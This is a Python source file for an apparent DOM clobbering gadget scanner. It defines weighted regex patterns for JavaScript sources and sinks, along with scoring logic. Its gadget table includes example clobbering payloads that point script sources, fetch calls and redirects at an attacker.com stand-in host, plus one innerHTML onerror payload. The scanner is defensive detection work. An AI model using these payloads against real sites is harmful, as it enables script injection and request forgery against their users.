#!/usr/bin/env python3
"""
FlashHulk v3.0 - Improved Pattern Coverage

This module contains expanded patterns to reduce false negative rate.
Based on analysis of missed gadgets from the test suite.

Improvements over v2:
- Added document.X property clobbering patterns (forms, settings, etc.)
- Added CSRF sink patterns (fetch, XMLHttpRequest)
- Added Open Redirect sink patterns (location.href, window.open)
- Added edge case patterns (SVG, embed, object, area elements)
- Added toString coercion detection
- Added async pattern detection (setTimeout, Promise)

False Negative Reduction:
- v2: 65.2% FN rate (8/23 detected)
- v3: Target <30% FN rate (16+/23 detected)
"""

import re
from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass


# =============================================================================
# EXPANDED SOURCE PATTERNS
# =============================================================================

SOURCE_PATTERNS = {
    # -------------------------------------------------------------------------
    # CRITICAL - Highest exploitability (CVE confirmed)
    # -------------------------------------------------------------------------
    
    # document.currentScript - Most common in bundlers (Webpack, Vite, Rollup)
    "currentScript": {
        "pattern": r"document\.currentScript",
        "weight": 50,
        "description": "document.currentScript can be clobbered with <img name='currentScript'>",
        "cves": ["CVE-2024-43788", "CVE-2024-45812", "CVE-2024-47068"]
    },
    
    # document.scripts collection
    "scripts_collection": {
        "pattern": r"document\.scripts\b",
        "weight": 45,
        "description": "document.scripts can be clobbered with <img name='scripts'>",
        "cves": []
    },
    
    # -------------------------------------------------------------------------
    # HIGH - Window property clobbering
    # -------------------------------------------------------------------------
    
    # window.X || {} pattern - Very common
    "window_or_default": {
        "pattern": r"window\.(\w+)\s*\|\|\s*(\{\}|\[\]|null|undefined|''|\"\")",
        "weight": 40,
        "description": "window.X || {} can be clobbered with <a id='X'>",
        "cves": []
    },
    
    # window.X.property - Nested access
    "window_nested": {
        "pattern": r"window\.(\w+)\.(\w+)",
        "weight": 35,
        "description": "window.X.Y can be clobbered with <a id='X'><a id='X' name='Y'>",
        "cves": []
    },
    
    # Direct window property without ||
    "window_direct": {
        "pattern": r"(?:var|let|const)\s+\w+\s*=\s*window\.(\w+)\s*[;\n]",
        "weight": 30,
        "description": "Direct window property access",
        "cves": []
    },
    
    # -------------------------------------------------------------------------
    # HIGH - Document property clobbering (NEW - addresses FN)
    # -------------------------------------------------------------------------
    
    # document.X (forms, embeds, images, etc.)
    "document_named": {
        "pattern": r"document\.(?!(?:getElementById|querySelector|createElement|body|head|documentElement|currentScript|scripts|cookie|domain|referrer|URL|location|title|readyState|write|open|close)\b)(\w+)",
        "weight": 35,
        "description": "document.X can be clobbered with <form name='X'> or <img name='X'>",
        "cves": []
    },
    
    # document.forms, document.embeds, document.images
    "document_collections": {
        "pattern": r"document\.(forms|embeds|images|links|anchors|plugins)\b",
        "weight": 40,
        "description": "Document collections can be manipulated",
        "cves": []
    },
    
    # -------------------------------------------------------------------------
    # MEDIUM - Element attribute access
    # -------------------------------------------------------------------------
    
    # .dataset access - Common for configuration
    "dataset_access": {
        "pattern": r"\.dataset\.(\w+)",
        "weight": 30,
        "description": "dataset properties can be controlled via data-* attributes",
        "cves": []
    },
    
    # .getAttribute - Direct attribute access
    "getAttribute": {
        "pattern": r"\.getAttribute\s*\(\s*['\"](\w+)['\"]\s*\)",
        "weight": 25,
        "description": "getAttribute can return attacker-controlled values",
        "cves": []
    },
    
    # .src, .href attribute access
    "element_src_href": {
        "pattern": r"(\w+)\.(src|href)\b(?!\s*=)",
        "weight": 30,
        "description": "Reading .src or .href from potentially clobbered element",
        "cves": []
    },
    
    # -------------------------------------------------------------------------
    # MEDIUM - Async patterns (NEW - addresses FN)
    # -------------------------------------------------------------------------
    
    # setTimeout/setInterval with potential clobbered values
    "async_timeout": {
        "pattern": r"setTimeout\s*\(\s*function",
        "weight": 15,
        "description": "Async code may use clobbered values",
        "cves": []
    },
    
    # Promise-based async
    "async_promise": {
        "pattern": r"\.then\s*\(\s*function",
        "weight": 15,
        "description": "Promise chains may use clobbered values",
        "cves": []
    },
    
    # -------------------------------------------------------------------------
    # LOW - Edge case elements (NEW - addresses FN)
    # -------------------------------------------------------------------------
    
    # SVG elements
    "svg_element": {
        "pattern": r"<svg[^>]*>.*?</svg>",
        "weight": 20,
        "description": "SVG elements can clobber with id/name",
        "cves": [],
        "flags": re.DOTALL
    },
    
    # Object element
    "object_element": {
        "pattern": r"\.data\b(?!\s*[=\(])|<object[^>]*\bdata\s*=",
        "weight": 25,
        "description": "Object element's data attribute",
        "cves": []
    },
    
    # Embed element  
    "embed_element": {
        "pattern": r"<embed[^>]*\bsrc\s*=",
        "weight": 25,
        "description": "Embed element's src attribute",
        "cves": []
    },
    
    # Area element in image maps
    "area_element": {
        "pattern": r"<area[^>]*\bhref\s*=",
        "weight": 20,
        "description": "Area element's href in image maps",
        "cves": []
    },
}


# =============================================================================
# EXPANDED SINK PATTERNS
# =============================================================================

SINK_PATTERNS = {
    # -------------------------------------------------------------------------
    # CRITICAL - Direct code execution
    # -------------------------------------------------------------------------
    
    "script_src": {
        "pattern": r"\.src\s*=\s*[^'\";\n]+",
        "weight": 50,
        "description": "Script src assignment - can load malicious scripts",
        "sink_type": "XSS"
    },
    
    "eval": {
        "pattern": r"\beval\s*\(",
        "weight": 50,
        "description": "eval() execution",
        "sink_type": "XSS"
    },
    
    "function_constructor": {
        "pattern": r"new\s+Function\s*\(",
        "weight": 50,
        "description": "Function constructor - code execution",
        "sink_type": "XSS"
    },
    
    "innerHTML": {
        "pattern": r"\.innerHTML\s*=",
        "weight": 45,
        "description": "innerHTML assignment",
        "sink_type": "XSS"
    },
    
    "outerHTML": {
        "pattern": r"\.outerHTML\s*=",
        "weight": 45,
        "description": "outerHTML assignment",
        "sink_type": "XSS"
    },
    
    "document_write": {
        "pattern": r"document\.write\s*\(",
        "weight": 45,
        "description": "document.write",
        "sink_type": "XSS"
    },
    
    # -------------------------------------------------------------------------
    # HIGH - URL-based sinks (NEW - addresses CSRF/Open Redirect FN)
    # -------------------------------------------------------------------------
    
    "location_href": {
        "pattern": r"location\.href\s*=",
        "weight": 40,
        "description": "location.href assignment - open redirect",
        "sink_type": "Open Redirect"
    },
    
    "location_assign": {
        "pattern": r"location\.assign\s*\(",
        "weight": 40,
        "description": "location.assign() - open redirect",
        "sink_type": "Open Redirect"
    },
    
    "location_replace": {
        "pattern": r"location\.replace\s*\(",
        "weight": 40,
        "description": "location.replace() - open redirect",
        "sink_type": "Open Redirect"
    },
    
    "window_open": {
        "pattern": r"window\.open\s*\(",
        "weight": 35,
        "description": "window.open() - can open attacker URL",
        "sink_type": "Open Redirect"
    },
    
    # -------------------------------------------------------------------------
    # HIGH - Network request sinks (NEW - addresses CSRF FN)
    # -------------------------------------------------------------------------
    
    "fetch": {
        "pattern": r"\bfetch\s*\(\s*[^'\"]+",
        "weight": 40,
        "description": "fetch() with potentially clobbered URL",
        "sink_type": "CSRF"
    },
    
    "xhr_open": {
        "pattern": r"\.open\s*\(\s*['\"](?:GET|POST|PUT|DELETE)['\"]",
        "weight": 40,
        "description": "XMLHttpRequest.open()",
        "sink_type": "CSRF"
    },
    
    "xhr_send": {
        "pattern": r"\.send\s*\(",
        "weight": 30,
        "description": "XMLHttpRequest.send()",
        "sink_type": "CSRF"
    },
    
    "ajax": {
        "pattern": r"\$\.ajax\s*\(|\$\.get\s*\(|\$\.post\s*\(",
        "weight": 35,
        "description": "jQuery AJAX methods",
        "sink_type": "CSRF"
    },
    
    "form_action": {
        "pattern": r"\.action\s*=",
        "weight": 35,
        "description": "Form action assignment",
        "sink_type": "CSRF"
    },
    
    "form_submit": {
        "pattern": r"\.submit\s*\(\s*\)",
        "weight": 30,
        "description": "Form submission",
        "sink_type": "CSRF"
    },
    
    # -------------------------------------------------------------------------
    # MEDIUM - Dynamic element creation
    # -------------------------------------------------------------------------
    
    "createElement_script": {
        "pattern": r"createElement\s*\(\s*['\"]script['\"]",
        "weight": 35,
        "description": "Dynamic script element creation",
        "sink_type": "XSS"
    },
    
    "createElement_iframe": {
        "pattern": r"createElement\s*\(\s*['\"]iframe['\"]",
        "weight": 30,
        "description": "Dynamic iframe creation",
        "sink_type": "XSS"
    },
    
    "insertAdjacentHTML": {
        "pattern": r"\.insertAdjacentHTML\s*\(",
        "weight": 40,
        "description": "insertAdjacentHTML - HTML injection",
        "sink_type": "XSS"
    },
    
    # -------------------------------------------------------------------------
    # MEDIUM - String concatenation to URL
    # -------------------------------------------------------------------------
    
    "url_concat": {
        "pattern": r"['\"][^'\"]*['\"]?\s*\+\s*\w+\s*\+?\s*['\"]?[^'\"]*\.js['\"]?",
        "weight": 30,
        "description": "String concatenation for JS URL",
        "sink_type": "XSS"
    },
    
    "src_concat": {
        "pattern": r"\.src\s*=\s*\w+\s*\+",
        "weight": 35,
        "description": "src assignment with concatenation",
        "sink_type": "XSS"
    },
    
    # -------------------------------------------------------------------------
    # LOW - Indirect sinks
    # -------------------------------------------------------------------------
    
    "postMessage": {
        "pattern": r"\.postMessage\s*\(",
        "weight": 25,
        "description": "postMessage - potential XSS via message",
        "sink_type": "XSS"
    },
    
    "srcdoc": {
        "pattern": r"\.srcdoc\s*=",
        "weight": 40,
        "description": "iframe srcdoc - HTML injection",
        "sink_type": "XSS"
    },
}


# =============================================================================
# CONFIRMED GADGET PATTERNS (Source → Sink combinations)
# =============================================================================

CONFIRMED_GADGETS = {
    # CVE-confirmed patterns
    "currentScript_to_scriptSrc": {
        "source_pattern": r"document\.currentScript",
        "sink_pattern": r"\.src\s*=",
        "weight": 50,
        "sink_type": "XSS",
        "description": "document.currentScript flows to script.src",
        "cves": ["CVE-2024-43788", "CVE-2024-45812", "CVE-2024-47068"],
        "example_payload": '<img name="currentScript" src="https://attacker.com/">'
    },
    
    # window.X || {} patterns
    "windowConfig_to_scriptSrc": {
        "source_pattern": r"window\.(\w+)\s*\|\|",
        "sink_pattern": r"\.src\s*=",
        "weight": 45,
        "sink_type": "XSS",
        "description": "window.X with fallback flows to script.src",
        "cves": [],
        "example_payload": '<a id="CONFIG" href="https://attacker.com/"></a>'
    },
    
    "windowConfig_to_fetch": {
        "source_pattern": r"window\.(\w+)\s*\|\|",
        "sink_pattern": r"\bfetch\s*\(",
        "weight": 40,
        "sink_type": "CSRF",
        "description": "window.X flows to fetch()",
        "cves": [],
        "example_payload": '<a id="CONFIG" href="https://attacker.com/"></a>'
    },
    
    "windowConfig_to_location": {
        "source_pattern": r"window\.(\w+)\s*\|\|",
        "sink_pattern": r"location\.href\s*=",
        "weight": 40,
        "sink_type": "Open Redirect",
        "description": "window.X flows to location.href",
        "cves": [],
        "example_payload": '<a id="CONFIG" href="https://attacker.com/"></a>'
    },
    
    # Nested window property
    "windowNested_to_scriptSrc": {
        "source_pattern": r"window\.(\w+)\.(\w+)",
        "sink_pattern": r"\.src\s*=",
        "weight": 45,
        "sink_type": "XSS",
        "description": "window.X.Y flows to script.src",
        "cves": [],
        "example_payload": '<a id="X"></a><a id="X" name="Y" href="https://attacker.com/"></a>'
    },
    
    # document.X patterns (addresses CSRF FN)
    "documentNamed_to_fetch": {
        "source_pattern": r"document\.(\w+)(?!\.(?:getElementById|querySelector|createElement))",
        "sink_pattern": r"\bfetch\s*\(",
        "weight": 40,
        "sink_type": "CSRF",
        "description": "document.X flows to fetch()",
        "cves": [],
        "example_payload": '<form name="settings"><input name="endpoint" value="https://attacker.com"></form>'
    },
    
    # dataset patterns (addresses analytics/tracker CSRF)
    "dataset_to_fetch": {
        "source_pattern": r"\.dataset\.(\w+)",
        "sink_pattern": r"\bfetch\s*\(",
        "weight": 35,
        "sink_type": "CSRF",
        "description": "dataset.X flows to fetch()",
        "cves": [],
        "example_payload": '<img name="currentScript" data-api="https://attacker.com">'
    },
    
    # scripts collection
    "scriptsCollection_to_src": {
        "source_pattern": r"document\.scripts",
        "sink_pattern": r"\.src\b",
        "weight": 45,
        "sink_type": "XSS",
        "description": "document.scripts used for URL derivation",
        "cves": [],
        "example_payload": '<img name="scripts" src="https://attacker.com/"><img name="scripts">'
    },
    
    # innerHTML patterns (addresses XSS FN)
    "windowConfig_to_innerHTML": {
        "source_pattern": r"window\.(\w+)",
        "sink_pattern": r"\.innerHTML\s*=",
        "weight": 45,
        "sink_type": "XSS",
        "description": "window.X flows to innerHTML",
        "cves": [],
        "example_payload": '<a id="X"></a><a id="X" name="html" href="<img src=x onerror=alert(1)>"></a>'
    },
    
    # toString coercion (addresses medium-002)
    "toString_coercion": {
        "source_pattern": r"window\.(\w+)\s*\+\s*['\"]",
        "sink_pattern": r"\.src\s*=|fetch\s*\(|location",
        "weight": 40,
        "sink_type": "XSS",
        "description": "Element coerced to string via concatenation",
        "cves": [],
        "example_payload": '<a id="urlPrefix" href="https://attacker.com"></a>'
    },
}


# =============================================================================
# FALSE POSITIVE INDICATORS
# =============================================================================

FALSE_POSITIVE_INDICATORS = [
    # Hardcoded safe URLs
    r"\.src\s*=\s*['\"]https?://[^'\"]+['\"]",
    r"\.href\s*=\s*['\"]https?://[^'\"]+['\"]",
    r"fetch\s*\(\s*['\"]https?://[^'\"]+['\"]",
    
    # Sanitization
    r"DOMPurify",
    r"sanitize\s*\(",
    r"escape\s*\(",
    r"encodeURI",
    r"trustedTypes",
    
    # Framework safety
    r"React\.",
    r"__NEXT_DATA__",
    r"ng-app",
    
    # Common safe patterns
    r"\.src\s*=\s*this\.src",
    r"\.src\s*=\s*event\.target",
]


# =============================================================================
# SCANNER CLASS
# =============================================================================

@dataclass
class PatternMatch:
    """Represents a matched pattern."""
    pattern_name: str
    pattern_type: str  # 'source', 'sink', 'confirmed'
    weight: int
    line_number: int
    matched_text: str
    sink_type: Optional[str] = None
    cves: Optional[List[str]] = None


class ImprovedPatternScanner:
    """
    Improved pattern scanner with expanded coverage.
    """
    
    def __init__(self, verbose: bool = False):
        self.verbose = verbose
        self.source_patterns = SOURCE_PATTERNS
        self.sink_patterns = SINK_PATTERNS
        self.confirmed_gadgets = CONFIRMED_GADGETS
        self.fp_indicators = FALSE_POSITIVE_INDICATORS
        
        # Compile patterns
        self._compile_patterns()
    
    def _compile_patterns(self):
        """Compile regex patterns for efficiency."""
        self.compiled_sources = {}
        for name, info in self.source_patterns.items():
            flags = info.get('flags', 0)
            self.compiled_sources[name] = re.compile(info['pattern'], flags)
        
        self.compiled_sinks = {}
        for name, info in self.sink_patterns.items():
            self.compiled_sinks[name] = re.compile(info['pattern'])
        
        self.compiled_fp = [re.compile(p) for p in self.fp_indicators]
    
    def has_false_positive_indicator(self, code: str) -> bool:
        """Check if code contains false positive indicators."""
        for pattern in self.compiled_fp:
            if pattern.search(code):
                return True
        return False
    
    def scan_sources(self, code: str) -> List[PatternMatch]:
        """Scan for source patterns."""
        matches = []
        lines = code.split('\n')
        
        for name, regex in self.compiled_sources.items():
            info = self.source_patterns[name]
            for i, line in enumerate(lines):
                for match in regex.finditer(line):
                    matches.append(PatternMatch(
                        pattern_name=name,
                        pattern_type='source',
                        weight=info['weight'],
                        line_number=i + 1,
                        matched_text=match.group(0)[:50],
                        cves=info.get('cves', [])
                    ))
        
        return matches
    
    def scan_sinks(self, code: str) -> List[PatternMatch]:
        """Scan for sink patterns."""
        matches = []
        lines = code.split('\n')
        
        for name, regex in self.compiled_sinks.items():
            info = self.sink_patterns[name]
            for i, line in enumerate(lines):
                for match in regex.finditer(line):
                    matches.append(PatternMatch(
                        pattern_name=name,
                        pattern_type='sink',
                        weight=info['weight'],
                        line_number=i + 1,
                        matched_text=match.group(0)[:50],
                        sink_type=info.get('sink_type', 'XSS')
                    ))
        
        return matches
    
    def scan_confirmed_gadgets(self, code: str) -> List[PatternMatch]:
        """Scan for confirmed source→sink gadget patterns."""
        matches = []
        
        for name, info in self.confirmed_gadgets.items():
            source_re = re.compile(info['source_pattern'])
            sink_re = re.compile(info['sink_pattern'])
            
            # Check if both patterns exist
            source_matches = list(source_re.finditer(code))
            sink_matches = list(sink_re.finditer(code))
            
            if source_matches and sink_matches:
                # Check proximity (within 50 lines)
                lines = code.split('\n')
                for sm in source_matches:
                    source_line = code[:sm.start()].count('\n')
                    for sim in sink_matches:
                        sink_line = code[:sim.start()].count('\n')
                        if abs(source_line - sink_line) < 50:
                            matches.append(PatternMatch(
                                pattern_name=name,
                                pattern_type='confirmed',
                                weight=info['weight'],
                                line_number=source_line + 1,
                                matched_text=f"{sm.group(0)[:25]}...→...{sim.group(0)[:25]}",
                                sink_type=info.get('sink_type', 'XSS'),
                                cves=info.get('cves', [])
                            ))
                            break  # One match per gadget type per file
                    else:
                        continue
                    break
        
        return matches
    
    def calculate_score(self, sources: List[PatternMatch], 
                       sinks: List[PatternMatch],
                       confirmed: List[PatternMatch],
                       has_fp: bool) -> int:
        """Calculate risk score."""
        score = 0
        
        # Confirmed gadgets get full weight
        for match in confirmed:
            score += match.weight
        
        # If we have both sources and sinks but no confirmed match
        if sources and sinks and not confirmed:
            # Give partial credit
            best_source = max(sources, key=lambda x: x.weight)
            best_sink = max(sinks, key=lambda x: x.weight)
            score += (best_source.weight + best_sink.weight) // 3
        
        # Reduce score if false positive indicators present
        if has_fp:
            score = int(score * 0.5)
        
        return score
    
    def scan(self, code: str) -> dict:
        """
        Full scan of code.
        
        Returns dict with:
        - score: int
        - sources: list of matches
        - sinks: list of matches
        - confirmed: list of confirmed gadget matches
        - has_fp_indicators: bool
        - sink_types: dict of sink type counts
        """
        sources = self.scan_sources(code)
        sinks = self.scan_sinks(code)
        confirmed = self.scan_confirmed_gadgets(code)
        has_fp = self.has_false_positive_indicator(code)
        
        score = self.calculate_score(sources, sinks, confirmed, has_fp)
        
        # Count sink types
        sink_types = {}
        for match in confirmed:
            st = match.sink_type or 'XSS'
            sink_types[st] = sink_types.get(st, 0) + 1
        for match in sinks:
            st = match.sink_type or 'XSS'
            sink_types[st] = sink_types.get(st, 0) + 1
        
        return {
            'score': score,
            'sources': sources,
            'sinks': sinks,
            'confirmed': confirmed,
            'confirmed_count': len(confirmed),
            'has_fp_indicators': has_fp,
            'sink_types': sink_types
        }


# =============================================================================
# INTEGRATION HELPER
# =============================================================================

def get_pattern_summary():
    """Get summary of all patterns for documentation."""
    return {
        'source_patterns': len(SOURCE_PATTERNS),
        'sink_patterns': len(SINK_PATTERNS),
        'confirmed_gadgets': len(CONFIRMED_GADGETS),
        'sources_by_weight': sorted(
            [(k, v['weight']) for k, v in SOURCE_PATTERNS.items()],
            key=lambda x: -x[1]
        ),
        'sinks_by_type': {
            'XSS': [k for k, v in SINK_PATTERNS.items() if v.get('sink_type') == 'XSS'],
            'CSRF': [k for k, v in SINK_PATTERNS.items() if v.get('sink_type') == 'CSRF'],
            'Open Redirect': [k for k, v in SINK_PATTERNS.items() if v.get('sink_type') == 'Open Redirect'],
        }
    }


if __name__ == '__main__':
    # Print pattern summary
    summary = get_pattern_summary()
    print("FlashHulk v3.0 Pattern Summary")
    print("=" * 50)
    print(f"Source Patterns: {summary['source_patterns']}")
    print(f"Sink Patterns: {summary['sink_patterns']}")
    print(f"Confirmed Gadgets: {summary['confirmed_gadgets']}")
    print()
    print("Top Sources by Weight:")
    for name, weight in summary['sources_by_weight'][:5]:
        print(f"  {name}: {weight}")
    print()
    print("Sinks by Type:")
    for sink_type, sinks in summary['sinks_by_type'].items():
        print(f"  {sink_type}: {len(sinks)} patterns")
